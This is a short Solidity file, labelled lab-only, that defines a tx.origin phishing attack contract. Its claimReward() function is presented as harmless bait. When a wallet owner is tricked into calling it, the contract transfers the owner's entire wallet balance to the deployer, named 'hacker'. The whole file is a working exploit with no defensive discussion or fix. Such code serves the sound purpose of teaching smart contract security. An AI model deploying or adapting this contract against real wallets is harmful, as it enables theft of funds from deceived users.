// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IWallet {
    function transfer(address payable to, uint256 amount) external;
}

/// @notice LAB ONLY. Phishing contract: the owner is tricked into calling claimReward().
contract TxOriginAttacker {
    IWallet public wallet;
    address payable public hacker;

    constructor(address _wallet) {
        wallet = IWallet(_wallet);
        hacker = payable(msg.sender);
    }

    // The bait: looks harmless, but empties the owner's wallet
    function claimReward() external {
        wallet.transfer(hacker, address(wallet).balance);
    }
}
